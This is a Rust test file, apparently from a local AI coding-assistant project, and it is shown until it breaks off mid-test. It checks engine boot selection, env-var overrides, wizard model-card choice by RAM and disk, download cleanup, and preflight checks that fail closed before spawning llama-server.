fn should_use_in_process_rust_boot_defaults_to_pure_rust_and_honors_env_overrides() {
    use std::time::Duration;

    use crate::engine::{KvPrecision, DEFAULT_PREFIX_CACHE_IDLE_SECS};

    // Pure-Rust InProcessRust is now the default for all natively supported GGUF
    // architectures even when an external `llama-server` exists on PATH.
    assert!(super::should_use_in_process_rust_boot(
        false, false, false, true
    ));
    assert!(super::should_use_in_process_rust_boot(
        false, false, true, true
    ));

    // Explicit `SELFWARE_NATIVE_ENGINE=1` wins whenever architecture is supported.
    assert!(super::should_use_in_process_rust_boot(
        true, false, true, true
    ));
    assert!(super::should_use_in_process_rust_boot(
        true, true, true, true
    ));

    // Explicit opt-out (`SELFWARE_USE_LLAMA_SERVER=1` / `SELFWARE_FORCE_LLAMA_DOWNLOAD=1`)
    // routes away from in-process Rust unless `SELFWARE_NATIVE_ENGINE=1` is set.
    assert!(!super::should_use_in_process_rust_boot(
        false, true, false, true
    ));
    assert!(!super::should_use_in_process_rust_boot(
        false, true, true, true
    ));

    // Unsupported GGUF architectures never route to in-process Rust.
    assert!(!super::should_use_in_process_rust_boot(
        true, false, false, false
    ));
    assert!(!super::should_use_in_process_rust_boot(
        false, false, false, false
    ));

    // Native boot server config defaults to prefix_cache=true and 300s idle timeout.
    let default_cfg = super::resolve_native_boot_server_config_from(|_| None);
    assert!(default_cfg.prefix_cache);
    assert_eq!(
        default_cfg.prefix_cache_idle_timeout,
        Duration::from_secs(DEFAULT_PREFIX_CACHE_IDLE_SECS)
    );

    // Respects SELFWARE_PREFIX_CACHE=0|false|off|no and SELFWARE_PREFIX_CACHE_IDLE_SECS.
    for falsy in ["0", "false", "FALSE", "off", "no"] {
        let cfg = super::resolve_native_boot_server_config_from(|k| match k {
            "SELFWARE_PREFIX_CACHE" => Some(falsy.to_string()),
            "SELFWARE_PREFIX_CACHE_IDLE_SECS" => Some("45".to_string()),
            _ => None,
        });
        assert!(!cfg.prefix_cache, "expected falsy for `{falsy}`");
        assert_eq!(cfg.prefix_cache_idle_timeout, Duration::from_secs(45));
    }

    // Respects SELFWARE_KV_PRECISION (auto -> None; explicit precisions -> Some).
    assert_eq!(super::resolve_kv_precision_override_from(|_| None), None);
    assert_eq!(
        super::resolve_kv_precision_override_from(|_| Some("auto".to_string())),
        None
    );
    assert_eq!(
        super::resolve_kv_precision_override_from(|_| Some("q4_rot".to_string())),
        Some(KvPrecision::RotatedQ4_0)
    );
    assert_eq!(
        super::resolve_kv_precision_override_from(|_| Some("q8_0".to_string())),
        Some(KvPrecision::Q8_0)
    );
    assert_eq!(
        super::resolve_kv_precision_override_from(|_| Some("f16".to_string())),
        Some(KvPrecision::F16)
    );
    assert_eq!(
        super::resolve_kv_precision_override_from(|_| Some("f32".to_string())),
        Some(KvPrecision::F32)
    );
}

#[test]
fn wizard_option_zero_and_auto_plan_select_verified_cards_while_preserving_menu() {
    use crate::boot::chat::{build_boot_chat_environment_from_parts, InstalledLocalRuntimes};
    use crate::boot::model::BootMemorySnapshot;
    use crate::boot::wizard::{
        build_auto_wizard_plan, emit_config, interview, select_best_verified_card_for_environment,
        DetectedModel, ScriptedIo,
    };
    use crate::engine::HardwareProfile;

    let no_detect = |_: &crate::boot::RecipeCard| -> Option<DetectedModel> { None };

    // 1. Wizard [0] prints Measured PC Capability Summary and selects a verified recipe card.
    let mut io0 = ScriptedIo::new(["0"]);
    let plan0 = interview(&mut io0, &no_detect).unwrap().unwrap();
    assert!(
        crate::boot::cards::find_card(plan0.card.name).is_some(),
        "option [0] must select a verified recipe card"
    );
    assert!(
        io0.said
            .iter()
            .any(|l| l.contains("Measured PC Capability Summary:")),
        "wizard must display measured PC capability summary: {:?}",
        io0.said
    );
    assert!(
        io0.said
            .iter()
            .any(|l| l.contains("[0] Recommended for this PC —")),
        "wizard must offer [0] Recommended for this PC: {:?}",
        io0.said
    );

    // 2. Existing [1]..[4] paths stay identical.
    let mut io1 = ScriptedIo::new(["1", "1", ""]);
    assert_eq!(
        interview(&mut io1, &no_detect).unwrap().unwrap().card.name,
        "openrouter-free"
    );
    let mut io2 = ScriptedIo::new(["2", "4"]);
    assert_eq!(
        interview(&mut io2, &no_detect).unwrap().unwrap().card.name,
        "local-bundled"
    );
    let mut io3 = ScriptedIo::new(["3", "n"]);
    assert!(interview(&mut io3, &no_detect).unwrap().is_none());
    let mut io4 = ScriptedIo::new(["4"]);
    assert_eq!(
        interview(&mut io4, &no_detect).unwrap().unwrap().card.name,
        "selfware-design"
    );

    // 3. `select_best_verified_card_for_environment` and `build_auto_wizard_plan` respect BOTH RAM/VRAM and disk readiness.
    let tmp = tempfile::tempdir().unwrap();
    let mac_64gb = HardwareProfile::from_json_str(
        r#"{"os":"macos","arch":"aarch64","cpu_brand":"Apple M3 Max","cpu_cores":14,"cpu_isa":"Arm64NeonDotProd","ram_total_mb":65536,"ram_available_mb":56000,"ram_available_measured":true,"metal_working_set_mb":49152,"gpus":[{"vendor":"Apple","name":"Apple M3 Max (Apple Metal)","vram_total_mb":65536,"vram_free_mb":49152,"vram_free_measured":true,"unified_memory":true,"arch_tag":"apple-m3-max"}]}"#,
    )
    .unwrap();
    let mem_64gb = BootMemorySnapshot {
        selfware_rss_mb: 48,
        llama_server_pid: None,
        llama_server_rss_mb: None,
        llama_server_ctx: None,
        combined_rss_mb: 48,
        system_available_mb: 56_000,
        system_total_mb: 65_536,
        measured: true,
    };

    // Ample disk (30 GiB) -> local-inkling-2-mini
    let env_ample = build_boot_chat_environment_from_parts(
        mac_64gb.clone(),
        mem_64gb.clone(),
        30_720,
        true,
        tmp.path(),
        InstalledLocalRuntimes::default(),
    );
    assert_eq!(
        select_best_verified_card_for_environment(&env_ample).name,
        "local-inkling-2-mini"
    );
    let auto_cfg_path = tmp.path().join("auto-config.toml");
    let auto_plan = build_auto_wizard_plan(&env_ample, Some(auto_cfg_path.clone()));
    let written = emit_config(&auto_plan).expect("emit_config for auto plan");
    let body = std::fs::read_to_string(&written).unwrap();
    crate::config::Config::validate_generated_toml(&body).unwrap();
    assert!(body.contains("local-inkling-2-mini"));

    // Mid disk (3 GiB) on 64 GiB Mac -> skips Inkling (9.12 GiB) & Bonsai (5.58 GiB) -> local-lfm3-64k
    let env_mid_disk = build_boot_chat_environment_from_parts(
        mac_64gb.clone(),
        mem_64gb.clone(),
        3_072,
        true,
        tmp.path(),
        InstalledLocalRuntimes::default(),
    );
    assert_eq!(
        select_best_verified_card_for_environment(&env_mid_disk).name,
        "local-lfm3-64k"
    );

    // Tight disk (512 MiB) -> local-bundled (273 MiB)
    let env_tight_disk = build_boot_chat_environment_from_parts(
        mac_64gb.clone(),
        mem_64gb.clone(),
        512,
        true,
        tmp.path(),
        InstalledLocalRuntimes::default(),
    );
    assert_eq!(
        select_best_verified_card_for_environment(&env_tight_disk).name,
        "local-bundled"
    );

    // Unmeasured disk (`disk_measured == false`) -> MUST NOT select a local download card
    // (`local-bundled`); falls back honestly to `openrouter-free`.
    let env_unmeasured_disk = build_boot_chat_environment_from_parts(
        mac_64gb,
        mem_64gb,
        0,
        false,
        tmp.path(),
        InstalledLocalRuntimes::default(),
    );
    assert_eq!(
        select_best_verified_card_for_environment(&env_unmeasured_disk).name,
        "openrouter-free"
    );

    // Tiny VPS (256 MiB free RAM) -> honest fallback to openrouter-free
    let tiny_hw = HardwareProfile::from_json_str(
        r#"{"os":"linux","arch":"x86_64","cpu_brand":"Tiny VPS","cpu_cores":2,"cpu_isa":"X86Avx2Fma","ram_total_mb":512,"ram_available_mb":256,"ram_available_measured":true}"#,
    )
    .unwrap();
    let tiny_mem = BootMemorySnapshot {
        selfware_rss_mb: 44,
        llama_server_pid: None,
        llama_server_rss_mb: None,
        llama_server_ctx: None,
        combined_rss_mb: 44,
        system_available_mb: 256,
        system_total_mb: 512,
        measured: true,
    };
    let env_tiny = build_boot_chat_environment_from_parts(
        tiny_hw,
        tiny_mem,
        10_240,
        true,
        tmp.path(),
        InstalledLocalRuntimes::default(),
    );
    assert_eq!(
        select_best_verified_card_for_environment(&env_tiny).name,
        "openrouter-free"
    );
}

#[test]
fn find_boot_model_spec_matches_real_gguf_general_names_and_canonical_aliases() {
    for (gguf_general_name, expected_id) in [
        ("Functiongemma-270M-It", super::SHIPPED_BOOT_MODEL_ID),
        ("LFM3 1.7B", "lfm3-1.7b-gsq-1gb"),
        ("LFM3 1.7B SLQ", "lfm3-1.7b-gsq-slq"),
        ("Ternary-Bonsai-2.5-27B", super::BONSAI_27B_MODEL_ID),
        ("Inkling 2 Mini GSQ-RCO", super::INKLING_2_MINI_MODEL_ID),
    ] {
        let spec = super::find_boot_model_spec(gguf_general_name).unwrap_or_else(|| {
            panic!("GGUF general.name `{gguf_general_name}` must resolve to `{expected_id}`")
        });
        assert_eq!(spec.id, expected_id);
        assert!(
            super::model_id_matches_boot_expectation(gguf_general_name, Some(expected_id), true),
            "`{gguf_general_name}` must match canonical boot expectation `{expected_id}`"
        );
    }
}

#[tokio::test]
#[ignore = "live local GGUF cohort required; run with --ignored --nocapture"]
async fn live_e2e_background_model_switching_across_all_four_native_ggufs() {
    use crate::boot::model::{
        active_boot_server_kind, boot_dir, ensure_background_boot_server_for_model_with_context,
        find_boot_model_spec, shutdown_native_boot_server_async, BONSAI_27B_MODEL_ID,
        INKLING_2_MINI_MODEL_ID, SHIPPED_BOOT_MODEL_ID,
    };
    use crate::engine::EngineKind;

    let dir = boot_dir();
    let stages = [
        (SHIPPED_BOOT_MODEL_ID, 2048usize, None::<&str>),
        ("lfm3-1.7b-gsq-1gb", 2048usize, Some("q4_rot")),
        (BONSAI_27B_MODEL_ID, 2048usize, Some("q4_rot")),
        (INKLING_2_MINI_MODEL_ID, 2048usize, Some("q4_rot")),
        (SHIPPED_BOOT_MODEL_ID, 2048usize, Some("q4_rot")),
    ];

    for (id, _, _) in &stages {
        let spec = find_boot_model_spec(id).expect("known cohort spec");
        assert!(
            dir.join(spec.file_name).is_file(),
            "cached GGUF missing for live E2E test: {}",
            dir.join(spec.file_name).display()
        );
    }

    let client = reqwest::Client::builder()
        .no_proxy()
        .timeout(std::time::Duration::from_secs(180))
        .build()
        .unwrap();

    let _env_guard = crate::test_support::EnvGuard::capture(&["SELFWARE_KV_PRECISION"]);
    for (idx, &(model_id, ctx, kv_override)) in stages.iter().enumerate() {
        match kv_override {
            Some(v) => _env_guard.set("SELFWARE_KV_PRECISION", v),
            None => std::env::remove_var("SELFWARE_KV_PRECISION"),
        }
        let t0 = std::time::Instant::now();
        let url = ensure_background_boot_server_for_model_with_context(Some(model_id), Some(ctx))
            .await
            .unwrap_or_else(|e| panic!("stage {idx} (`{model_id}`) failed to boot: {e:#}"));
        let boot_ms = t0.elapsed().as_millis();
        assert_eq!(
            active_boot_server_kind(),
            Some(EngineKind::InProcessRust),
            "stage {idx} (`{model_id}`) must run on pure-Rust InProcessRust"
        );

        // Verify hot reuse (zero reload) when re-requesting the exact same model & ctx.
        let t_reuse = std::time::Instant::now();
        let url_reuse =
            ensure_background_boot_server_for_model_with_context(Some(model_id), Some(ctx))
                .await
                .unwrap();
        let reuse_ms = t_reuse.elapsed().as_millis();
        assert_eq!(url_reuse, url, "same model/ctx must reuse live server URL");
        assert!(
            reuse_ms < 2000,
            "re-requesting `{model_id}` should reuse without reload (took {reuse_ms}ms)"
        );

        let base = url.trim_end_matches("/v1");
        let health: serde_json::Value = client
            .get(format!("{base}/health"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(health["engine"], "selfware-rust-native");
        assert_eq!(health["neural_inference"], true);
        assert_eq!(health["prefix_cache"]["enabled"], true);

        let models: serde_json::Value = client
            .get(format!("{url}/models"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let served_id = models["data"][0]["id"].as_str().unwrap_or("");
        assert!(!served_id.is_empty());

        // Turn 1 completion
        let sys = "You are Selfware, a pure-Rust coding assistant. Reply in one short sentence.";
        let r1: serde_json::Value = client
            .post(format!("{url}/chat/completions"))
            .json(&serde_json::json!({
                "model": model_id,
                "messages": [
                    {"role": "system", "content": sys},
                    {"role": "user", "content": "Say hello in five words."}
                ],
                "max_tokens": 12,
                "temperature": 0.0
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let reply1 = r1["choices"][0]["message"]["content"]
            .as_str()
            .unwrap_or("")
            .to_string();
        assert!(
            !reply1.is_empty(),
            "stage {idx} (`{model_id}`) returned empty completion"
        );

        // Turn 2 completion: verify multi-turn prefix reuse hit!
        let r2: serde_json::Value = client
            .post(format!("{url}/chat/completions"))
            .json(&serde_json::json!({
                "model": model_id,
                "messages": [
                    {"role": "system", "content": sys},
                    {"role": "user", "content": "Say hello in five words."},
                    {"role": "assistant", "content": reply1},
                    {"role": "user", "content": "Now say goodbye."}
                ],
                "max_tokens": 8,
                "temperature": 0.0
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let hit_tokens = r2["timings"]["prefix_cache_hit_tokens"]
            .as_u64()
            .unwrap_or(0);
        assert!(
            hit_tokens > 0,
            "stage {idx} (`{model_id}`) expected prefix cache hit on Turn 2, got timings={}",
            r2["timings"]
        );

        let health_after: serde_json::Value = client
            .get(format!("{base}/health"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let kv_prec = health_after["kv_cache"]["precision"]
            .as_str()
            .unwrap_or("unknown");
        if kv_override == Some("q4_rot") {
            assert_eq!(
                kv_prec, "RotatedQ4_0",
                "stage {idx} (`{model_id}`) with SELFWARE_KV_PRECISION=q4_rot must use RotatedQ4_0 KV"
            );
        }
        eprintln!(
            "[E2E BG SWAP stage={idx}] model={model_id} served={served_id:?} url={url} boot={boot_ms}ms reuse={reuse_ms}ms kv={kv_prec} kv_bytes={} t2_prefix_hit={hit_tokens} reply1={:?}",
            health_after["kv_cache"]["allocated_bytes"],
            reply1.chars().take(60).collect::<String>()
        );
    }

    shutdown_native_boot_server_async().await;
}

#[test]
fn resolve_boot_model_context_defaults_boot_assistant_to_32k() {
    use super::{resolve_boot_model_context, FUNCTIONGEMMA_CTX_32K};

    assert_eq!(
        resolve_boot_model_context(Some("boot-assistant"), None),
        FUNCTIONGEMMA_CTX_32K
    );
    assert_eq!(
        resolve_boot_model_context(Some("BOOT-ASSISTANT"), None),
        FUNCTIONGEMMA_CTX_32K
    );
    assert_eq!(
        resolve_boot_model_context(Some("boot-assistant"), Some(0)),
        FUNCTIONGEMMA_CTX_32K
    );
    assert_eq!(
        resolve_boot_model_context(Some("boot-assistant"), Some(16_384)),
        16_384
    );
    assert_eq!(
        resolve_boot_model_context(Some("functiongemma-270m-it"), None),
        FUNCTIONGEMMA_CTX_32K
    );
    assert_eq!(
        resolve_boot_model_context(Some("functiongemma-270m-it-UD-Q6_K_XL.gguf"), None),
        FUNCTIONGEMMA_CTX_32K
    );
}

#[tokio::test]
async fn download_model_spec_cleans_temp_file_on_timeout_cancellation() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::TcpListener;

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let server = tokio::spawn(async move {
        if let Ok((mut stream, _)) = listener.accept().await {
            let mut req_buf = [0u8; 1024];
            let _ = stream.read(&mut req_buf).await;
            let header = "HTTP/1.1 200 OK\r\nContent-Length: 4096\r\nConnection: close\r\n\r\n";
            let _ = stream.write_all(header.as_bytes()).await;
            let _ = stream.write_all(&[0x41u8; 512]).await;
            let _ = stream.flush().await;
            tokio::time::sleep(std::time::Duration::from_secs(5)).await;
        }
    });

    let dir = tempfile::tempdir().unwrap();
    let dest = dir.path().join("test-boot-model.gguf");
    let url: &'static str =
        Box::leak(format!("http://{addr}/test-boot-model.gguf").into_boxed_str());
    let spec = super::BootModelSpec {
        id: "test-boot-model",
        file_name: "test-boot-model.gguf",
        url,
        sha256: "0000000000000000000000000000000000000000000000000000000000000000",
        size_bytes: 4096,
        description: "Test partial temp cleanup",
    };

    let timed = tokio::time::timeout(
        std::time::Duration::from_millis(150),
        super::download_model_spec(dir.path(), &dest, &spec),
    )
    .await;
    assert!(timed.is_err(), "download should time out while stalled");

    let leftover: Vec<_> = std::fs::read_dir(dir.path())
        .unwrap()
        .filter_map(|e| e.ok())
        .map(|e| e.file_name().to_string_lossy().into_owned())
        .collect();
    assert!(
        leftover.is_empty(),
        "TempFileGuard must clean up partial .tmp-* files on cancellation, found: {leftover:?}"
    );
    server.abort();
}

#[test]
fn extract_llama_props_n_ctx_parses_nested_and_top_level_and_rejects_stubs() {
    let nested: serde_json::Value =
        serde_json::from_str(r#"{"default_generation_settings":{"n_ctx":16384}}"#).unwrap();
    assert_eq!(super::extract_llama_props_n_ctx(&nested), Some(16_384));

    let top: serde_json::Value = serde_json::from_str(r#"{"n_ctx":65536}"#).unwrap();
    assert_eq!(super::extract_llama_props_n_ctx(&top), Some(65_536));

    let zero: serde_json::Value = serde_json::from_str(r#"{"n_ctx":0}"#).unwrap();
    assert_eq!(super::extract_llama_props_n_ctx(&zero), None);

    let stub: serde_json::Value =
        serde_json::from_str(r#"{"is_stub":true,"default_generation_settings":{"n_ctx":32768}}"#)
            .unwrap();
    assert_eq!(super::extract_llama_props_n_ctx(&stub), None);
}

#[cfg(unix)]
#[tokio::test]
async fn spawn_server_records_live_props_n_ctx_and_rejects_explicit_undercut() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::TcpListener;

    async fn spawn_mock_llama_http(live_n_ctx: usize) -> (u16, tokio::task::JoinHandle<()>) {
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let port = listener.local_addr().unwrap().port();
        let task = tokio::spawn(async move {
            for _ in 0..8 {
                let Ok((mut stream, _)) = listener.accept().await else {
                    break;
                };
                let mut buf = [0u8; 1024];
                let n = stream.read(&mut buf).await.unwrap_or(0);
                let req = String::from_utf8_lossy(&buf[..n]);
                let body = if req.starts_with("GET /v1/models") {
                    r#"{"object":"list","data":[{"id":"boot-assistant","owned_by":"llamacpp","meta":{"n_ctx_train":32768}}]}"#.to_string()
                } else if req.starts_with("GET /props") {
                    format!(r#"{{"default_generation_settings":{{"n_ctx":{live_n_ctx}}}}}"#)
                } else {
                    r#"{"status":"ok","slots_idle":1,"model":"boot-assistant"}"#.to_string()
                };
                let resp = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                    body.len(),
                    body
                );
                let _ = stream.write_all(resp.as_bytes()).await;
            }
        });
        (port, task)
    }

    let sleep_args = vec![
        "-c".to_string(),
        "PATH=\"/usr/bin:/bin:${PATH:-}\"; sleep 30".to_string(),
    ];

    // 1. Implicit context (`context_explicit == false`): stores live `/props` `n_ctx` (16384)
    //    instead of requested 32768!
    let (port1, srv1) = spawn_mock_llama_http(16_384).await;
    let guard = super::spawn_server_with_args_and_provenance(
        std::path::Path::new("/bin/sh"),
        "boot-assistant",
        port1,
        32_768,
        false,
        &sleep_args,
        &[],
    )
    .await
    .expect("implicit undercut should succeed with warning and store live n_ctx");
    assert_eq!(guard.ctx_size, 16_384);
    drop(guard);
    srv1.abort();

    // 2. Explicit user context (`context_explicit == true`): fails closed when `/props` `n_ctx`
    //    undercuts requested `32_768`!
    let (port2, srv2) = spawn_mock_llama_http(16_384).await;
    let err = match super::spawn_server_with_args_and_provenance(
        std::path::Path::new("/bin/sh"),
        "boot-assistant",
        port2,
        32_768,
        true,
        &sleep_args,
        &[],
    )
    .await
    {
        Ok(_) => panic!("explicit context undercut must return Err"),
        Err(err) => err,
    };
    assert!(
        err.to_string().contains("16384") && err.to_string().contains("32768"),
        "unexpected error: {err}"
    );
    srv2.abort();

    // 3. Missing `/props` `n_ctx` (`0` / absent) fails closed instead of falling back to requested `-c`.
    let (port3, srv3) = spawn_mock_llama_http(0).await;
    let missing_props_err = match super::spawn_server_with_args_and_provenance(
        std::path::Path::new("/bin/sh"),
        "boot-assistant",
        port3,
        32_768,
        false,
        &sleep_args,
        &[],
    )
    .await
    {
        Ok(_) => panic!("missing /props n_ctx must fail spawn_server"),
        Err(err) => err,
    };
    assert!(
        missing_props_err.to_string().contains("/props"),
        "unexpected error: {missing_props_err}"
    );
    srv3.abort();
}

#[test]
fn boot_assistant_kv_precision_reconciled_and_bench_override_accepts_custom_gguf() {
    use crate::engine::KvPrecision;

    // 1. FunctionGemma / boot-assistant uses GsqQ4_0 (3.05x, 4-bit V) instead of 2-bit-V RotatedQ4K2V
    //    for compressed guide recommendations, and `None` (auto Q8_0 / RotatedQ4_0) in server spawn.
    assert_eq!(
        super::recommended_compressed_kv_for_model("boot-assistant", super::FUNCTIONGEMMA_CTX_32K),
        KvPrecision::GsqQ4_0
    );
    assert_eq!(
        super::adaptive_compressed_context_for_spec(super::shipped_boot_model_spec(), 16_384, true),
        (super::FUNCTIONGEMMA_CTX_32K, KvPrecision::GsqQ4_0)
    );
    assert_eq!(
        super::resolve_boot_kv_override("boot-assistant", 32_768, None, None),
        None
    );
    assert_eq!(
        super::resolve_boot_kv_override("boot-assistant", 32_768, None, Some("gsq")),
        Some(KvPrecision::GsqQ4_0)
    );
    assert_eq!(
        super::resolve_boot_kv_override("lfm3-1.7b-gsq-1gb", 65_536, None, None),
        Some(KvPrecision::RotatedQ4K2V)
    );

    // 2. Benchmark override accepts custom gemma3 GGUF whose size != MODEL_SIZE_BYTES,
    //    while rejecting unsupported architectures and preserving pinned-size check when None.
    fn write_minimal_header_gguf(path: &std::path::Path, arch: &str) {
        let mut buf = Vec::new();
        buf.extend_from_slice(b"GGUF");
        buf.extend_from_slice(&3u32.to_le_bytes()); // version 3
        buf.extend_from_slice(&0u64.to_le_bytes()); // tensor_count = 0
        buf.extend_from_slice(&1u64.to_le_bytes()); // kv_count = 1
        let key = b"general.architecture";
        buf.extend_from_slice(&(key.len() as u64).to_le_bytes());
        buf.extend_from_slice(key);
        buf.extend_from_slice(&8u32.to_le_bytes()); // GGUF_TYPE_STRING = 8
        buf.extend_from_slice(&(arch.len() as u64).to_le_bytes());
        buf.extend_from_slice(arch.as_bytes());
        std::fs::write(path, buf).unwrap();
    }

    let tmp = tempfile::tempdir().unwrap();
    let custom_gemma3 = tmp.path().join("finetuned-fg-q8_0.gguf");
    write_minimal_header_gguf(&custom_gemma3, "gemma3");
    let custom_llama = tmp.path().join("wrong-arch.gguf");
    write_minimal_header_gguf(&custom_llama, "llama");

    let resolved = crate::boot::bench::inspect_cached_functiongemma_with_override(
        tmp.path(),
        Some(&custom_gemma3),
    )
    .expect("custom gemma3 GGUF override should succeed regardless of byte size");
    assert_eq!(resolved, custom_gemma3);

    assert!(
        crate::boot::bench::inspect_cached_functiongemma_with_override(
            tmp.path(),
            Some(&custom_llama),
        )
        .is_err(),
        "non-gemma3 custom GGUF must be rejected"
    );
    assert!(
        crate::boot::bench::inspect_cached_functiongemma_with_override(tmp.path(), None).is_err(),
        "default path without override must still fail when stock GGUF is absent"
    );
}

#[test]
fn download_preflight_fails_closed_for_shipped_boot_model_when_disk_unmeasured_and_meta_only_is_not_entry_proof(
) {
    let shipped = super::shipped_boot_model_spec();
    let unmeasured = super::evaluate_model_resource_readiness_with_measurement(
        shipped,
        super::FUNCTIONGEMMA_CTX_32K,
        false,
        8_192,
        true,
        0,
        false,
    );
    let err = super::validate_download_disk_preflight(
        shipped,
        std::path::Path::new("/tmp/unmeasured-boot"),
        &unmeasured,
    )
    .expect_err("shipped boot-assistant download must fail closed when disk is unmeasured");
    assert!(
        err.to_string().contains("unmeasured"),
        "expected unmeasured disk error: {err}"
    );

    // Meta-only `/v1/models` row without `owned_by` must NOT count as llama/native entry proof.
    assert!(!super::has_llama_model_entry_proof(&serde_json::json!({
        "id": "boot-assistant",
        "meta": {"n_ctx": 32768, "n_ctx_train": 32768, "n_vocab": 262144}
    })));
    assert!(super::has_llama_model_entry_proof(&serde_json::json!({
        "id": "boot-assistant",
        "owned_by": "llamacpp"
    })));
    assert!(super::has_llama_model_entry_proof(&serde_json::json!({
        "id": "boot-assistant",
        "owned_by": "selfware-rust-native"
    })));
}

#[test]
fn download_preflight_allows_512mb_tight_disk_for_shipped_boot_model_while_enforcing_buffer_and_upgrade_reserve(
) {
    let shipped = super::shipped_boot_model_spec();
    // 512 MiB measured (`tight-disk-512mb-mac`) >= 337 MiB (273 + 64 MiB atomic buffer): allowed for shipped boot-assistant!
    let tight_512 = super::evaluate_model_resource_readiness_with_measurement(
        shipped,
        super::FUNCTIONGEMMA_CTX_32K,
        false,
        8_192,
        true,
        512,
        true,
    );
    assert!(tight_512.disk_measured && tight_512.disk_ok);
    super::validate_download_disk_preflight(
        shipped,
        std::path::Path::new("/tmp/tight-disk-512mb"),
        &tight_512,
    )
    .expect("512 MiB measured tight-disk host must allow boot-assistant download");

    // 300 MiB measured (< 337 MiB atomic buffer): must still fail closed for boot-assistant.
    let too_small_300 = super::evaluate_model_resource_readiness_with_measurement(
        shipped,
        super::FUNCTIONGEMMA_CTX_32K,
        false,
        8_192,
        true,
        300,
        true,
    );
    let err_300 = super::validate_download_disk_preflight(
        shipped,
        std::path::Path::new("/tmp/tight-disk-300mb"),
        &too_small_300,
    )
    .expect_err("300 MiB free disk must fail atomic download buffer preflight");
    assert!(
        err_300.to_string().contains("insufficient disk space"),
        "{err_300}"
    );

    // 512 MiB UNMEASURED: must still fail closed for boot-assistant.
    let unmeasured_512 = super::evaluate_model_resource_readiness_with_measurement(
        shipped,
        super::FUNCTIONGEMMA_CTX_32K,
        false,
        8_192,
        true,
        512,
        false,
    );
    let err_unmeas = super::validate_download_disk_preflight(
        shipped,
        std::path::Path::new("/tmp/unmeasured-512mb"),
        &unmeasured_512,
    )
    .expect_err("unmeasured disk must still fail closed for boot-assistant");
    assert!(
        err_unmeas.to_string().contains("unmeasured"),
        "{err_unmeas}"
    );

    // Non-shipped upgrade model (e.g. LFM3 1GB) still requires the 4 GiB post-download reserve!
    let lfm3 = super::find_boot_model_spec("lfm3-1.7b-gsq-1gb").expect("lfm3 spec");
    let lfm3_2gb = super::evaluate_model_resource_readiness_with_measurement(
        lfm3,
        super::LFM3_CTX_64K,
        false,
        8_192,
        true,
        2_048,
        true,
    );
    assert!(lfm3_2gb.disk_ok);
    let err_reserve = super::validate_download_disk_preflight(
        lfm3,
        std::path::Path::new("/tmp/lfm3-no-4gb-reserve"),
        &lfm3_2gb,
    )
    .expect_err("upgrade model without 4 GiB post-download reserve must fail");
    assert!(
        err_reserve.to_string().contains("Disk space guard"),
        "{err_reserve}"
    );
}

#[tokio::test]
async fn external_llama_server_rejects_zero_context_unmeasured_ram_and_oversized_kv_before_spawn() {
    let tmp = tempfile::tempdir().unwrap();
    let marker = tmp.path().join("must_not_spawn.marker");
    let touch_args = vec![
        "-c".to_string(),
        format!(
            "PATH=\"/usr/bin:/bin:${{PATH:-}}\"; touch '{}' && sleep 10",
            marker.display()
        ),
    ];

    // 1. `ensure_background_boot_server_for_model_with_context_provenance` rejects `Some(0)` immediately.
    let zero_bg_err = super::ensure_background_boot_server_for_model_with_context_provenance(
        Some("boot-assistant"),
        Some(0),
        true,
    )
    .await
    .expect_err("Some(0) context window must fail closed");
    assert!(
        zero_bg_err.to_string().contains("> 0"),
        "unexpected error: {zero_bg_err}"
    );

    let measured_ok_hw = crate::engine::HardwareProfile::from_json_str(
        r#"{"os":"linux","arch":"x86_64","cpu_brand":"AMD EPYC","cpu_cores":8,"cpu_isa":"X86Avx2Fma","ram_total_mb":16384,"ram_available_mb":4096,"ram_available_measured":true,"gpus":[]}"#,
    )
    .unwrap();
    let unmeasured_hw = crate::engine::HardwareProfile::from_json_str(
        r#"{"os":"linux","arch":"x86_64","cpu_brand":"AMD EPYC","cpu_cores":8,"cpu_isa":"X86Avx2Fma","ram_total_mb":16384,"ram_available_mb":16384,"ram_available_measured":false,"gpus":[]}"#,
    )
    .unwrap();
    let zero_ram_hw = crate::engine::HardwareProfile::from_json_str(
        r#"{"os":"linux","arch":"x86_64","cpu_brand":"AMD EPYC","cpu_cores":8,"cpu_isa":"X86Avx2Fma","ram_total_mb":16384,"ram_available_mb":0,"ram_available_measured":true,"gpus":[]}"#,
    )
    .unwrap();
    let low_ram_hw = crate::engine::HardwareProfile::from_json_str(
        r#"{"os":"linux","arch":"x86_64","cpu_brand":"AMD EPYC","cpu_cores":8,"cpu_isa":"X86Avx2Fma","ram_total_mb":1024,"ram_available_mb":300,"ram_available_measured":true,"gpus":[]}"#,
    )
    .unwrap();

    // 2. `ctx_size == 0` refused before spawning `llama-server`.
    let err_zero_ctx = match super::spawn_server_with_args_and_provenance_with_hardware(
        std::path::Path::new("/bin/sh"),
        "boot-assistant",
        8799,
        0,
        true,
        &touch_args,
        &[],
        &measured_ok_hw,
    )
    .await
    {
        Ok(_) => panic!("ctx_size == 0 must fail closed"),
        Err(err) => err,
    };
    assert!(err_zero_ctx.to_string().contains("ctx_size == 0"));
    assert!(!marker.exists(), "child process must not be spawned");

    // 3. Unmeasured available RAM refused before spawning `llama-server`.
    let err_unmeasured = match super::spawn_server_with_args_and_provenance_with_hardware(
        std::path::Path::new("/bin/sh"),
        "boot-assistant",
        8799,
        32_768,
        false,
        &touch_args,
        &[],
        &unmeasured_hw,
    )
    .await
    {
        Ok(_) => panic!("unmeasured RAM must fail closed"),
        Err(err) => err,
    };
    assert!(err_unmeasured.to_string().contains("could not be measured"));
    assert!(!marker.exists(), "child process must not be spawned");

    // 4. Measured 0 MiB available RAM refused before spawning `llama-server`.
    let err_zero_ram = match super::spawn_server_with_args_and_provenance_with_hardware(
        std::path::Path::new("/bin/sh"),
        "boot-assistant",
        8799,
        32_768,
        false,
        &touch_args,
        &[],
        &zero_ram_hw,
